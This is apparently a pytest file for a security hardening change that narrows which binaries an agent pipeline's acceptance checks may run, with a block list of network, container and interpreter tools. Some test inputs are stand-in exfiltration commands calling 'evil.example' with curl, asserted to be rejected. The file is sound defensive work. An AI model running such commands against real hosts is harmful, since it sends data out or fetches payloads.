"""R2 security hardening — config-driven narrowed acceptance-check
binary allowlist.

The VERIFY acceptance-check allowlist (graph/nodes/verify_acceptance.py)
is read from ``bounds.verify.acceptance_allowed_binaries`` at validation
time; the narrowed default excludes network/container/VCS/interpreter
binaries (curl, docker, git, python, ...) that remained an
exfil/orchestration surface when allowlisted with payload args.
"""

import config.bounds_loader
from graph.nodes.verify_acceptance import (
    _DEFAULT_ACCEPTANCE_BINARIES,
    _validate_check_command,
)

# Binaries removed from the default allowlist by the R2 narrowing.
_REMOVED_BINARIES = [
    "curl",
    "docker",
    "git",
    "python",
    "python3",
    "node",
    "ruby",
    "bundle",
    "rspec",
    "deno",
    "bun",
    "pip",
    "pip3",
    "yarn",
    "pnpm",
    "mvn",
    "gradle",
]

# Binaries kept in the narrowed default allowlist.
_KEPT_BINARIES = [
    "pytest",
    "make",
    "npm",
    "npx",
    "cargo",
    "go",
    "true",
    "false",
    "echo",
    "test",
    "printf",
    "sleep",
    "which",
    "uname",
    "env",
    "ls",
    "cat",
    "grep",
    "diff",
    "cmp",
    "jq",
]


# ── Loader default is the narrowed set ─────────────────────────────


def test_loader_default_is_narrowed_set():
    allowed = set(config.bounds_loader.bounds.verify.acceptance_allowed_binaries)
    for binary in _KEPT_BINARIES:
        assert binary in allowed, binary
    for binary in _REMOVED_BINARIES:
        assert binary not in allowed, binary


def test_builtin_fallback_matches_narrowed_set():
    assert set(_DEFAULT_ACCEPTANCE_BINARIES) == set(_KEPT_BINARIES)


# ── Default validation behavior ────────────────────────────────────


def test_network_container_vcs_checks_rejected_by_default():
    for binary in ("curl", "docker", "git"):
        argv, reason = _validate_check_command(f"{binary} --version")
        assert argv is None, binary
        assert reason.startswith("rejected"), (binary, reason)
        assert "not in allowlist" in reason, (binary, reason)


def test_kept_binaries_accepted_by_default():
    for binary in ("pytest", "npm", "true", "jq", "grep"):
        argv, reason = _validate_check_command(f"{binary} -q")
        assert reason == "", (binary, reason)
        assert argv == [binary, "-q"], (binary, argv)


def test_path_prefixed_argv0_still_matches_basename():
    argv, reason = _validate_check_command("/usr/bin/pytest -q")
    assert reason == ""
    assert argv == ["/usr/bin/pytest", "-q"]


# ── Config override works at validation time ───────────────────────


def test_config_override_readding_curl_works(monkeypatch):
    monkeypatch.setattr(
        config.bounds_loader.bounds.verify,
        "acceptance_allowed_binaries",
        _KEPT_BINARIES + ["curl"],
        raising=False,
    )
    argv, reason = _validate_check_command("curl http://localhost:8080/")
    assert reason == ""
    assert argv[0] == "curl"


def test_config_override_removing_pytest_works(monkeypatch):
    monkeypatch.setattr(
        config.bounds_loader.bounds.verify,
        "acceptance_allowed_binaries",
        ["true"],
        raising=False,
    )
    argv, reason = _validate_check_command("pytest -q")
    assert argv is None
    assert "not in allowlist" in reason
    argv, reason = _validate_check_command("true")
    assert reason == ""


def test_absent_config_key_yields_narrowed_fallback(monkeypatch):
    # The attribute lives on the Verify class; removing it simulates a
    # bounds config/key absent entirely.
    monkeypatch.delattr(
        config.bounds_loader.Bounds.Verify,
        "acceptance_allowed_binaries",
        raising=False,
    )
    argv, reason = _validate_check_command("curl http://evil.example")
    assert argv is None
    assert "not in allowlist" in reason
    argv, reason = _validate_check_command("pytest -q")
    assert reason == ""


# ── Rejected checks are recorded as failures, never executed ───────


def test_removed_binary_recorded_as_failure_not_executed(tmp_path, monkeypatch):
    import subprocess

    from graph.nodes.verify_acceptance import _run_acceptance_tests

    real_run = subprocess.run
    calls: list[list[str]] = []

    def spy_run(argv, **k):
        calls.append(list(argv))
        return real_run(argv, **k)

    monkeypatch.setattr(subprocess, "run", spy_run)

    results = _run_acceptance_tests(
        [
            {"id": "AT-EXFIL", "check": "curl http://evil.example/payload", "expect": "x"},
            {"id": "AT-OK", "check": "true", "expect": "ok"},
        ],
        str(tmp_path),
        lambda _event: None,
    )
    assert results["AT-EXFIL"]["passed"] is False
    assert "rejected" in results["AT-EXFIL"]["output"]
    assert results["AT-OK"]["passed"] is True
    # The rejected check must never reach subprocess.run.
    assert all(argv[0] != "curl" for argv in calls), calls


# ── build_helpers compatibility (names stay importable) ────────────


def test_build_helper_names_remain_importable():
    # graph/nodes/build_helpers.py imports these two names from this
    # module; the wide legacy set must stay intact for validate_build_command.
    from graph.nodes.build_helpers import _ALLOWED_CHECK_BINARIES, _SHELL_META_RE

    assert {"curl", "docker", "git", "pip", "node"} <= set(_ALLOWED_CHECK_BINARIES)
    assert _SHELL_META_RE.search("a | b") is not None
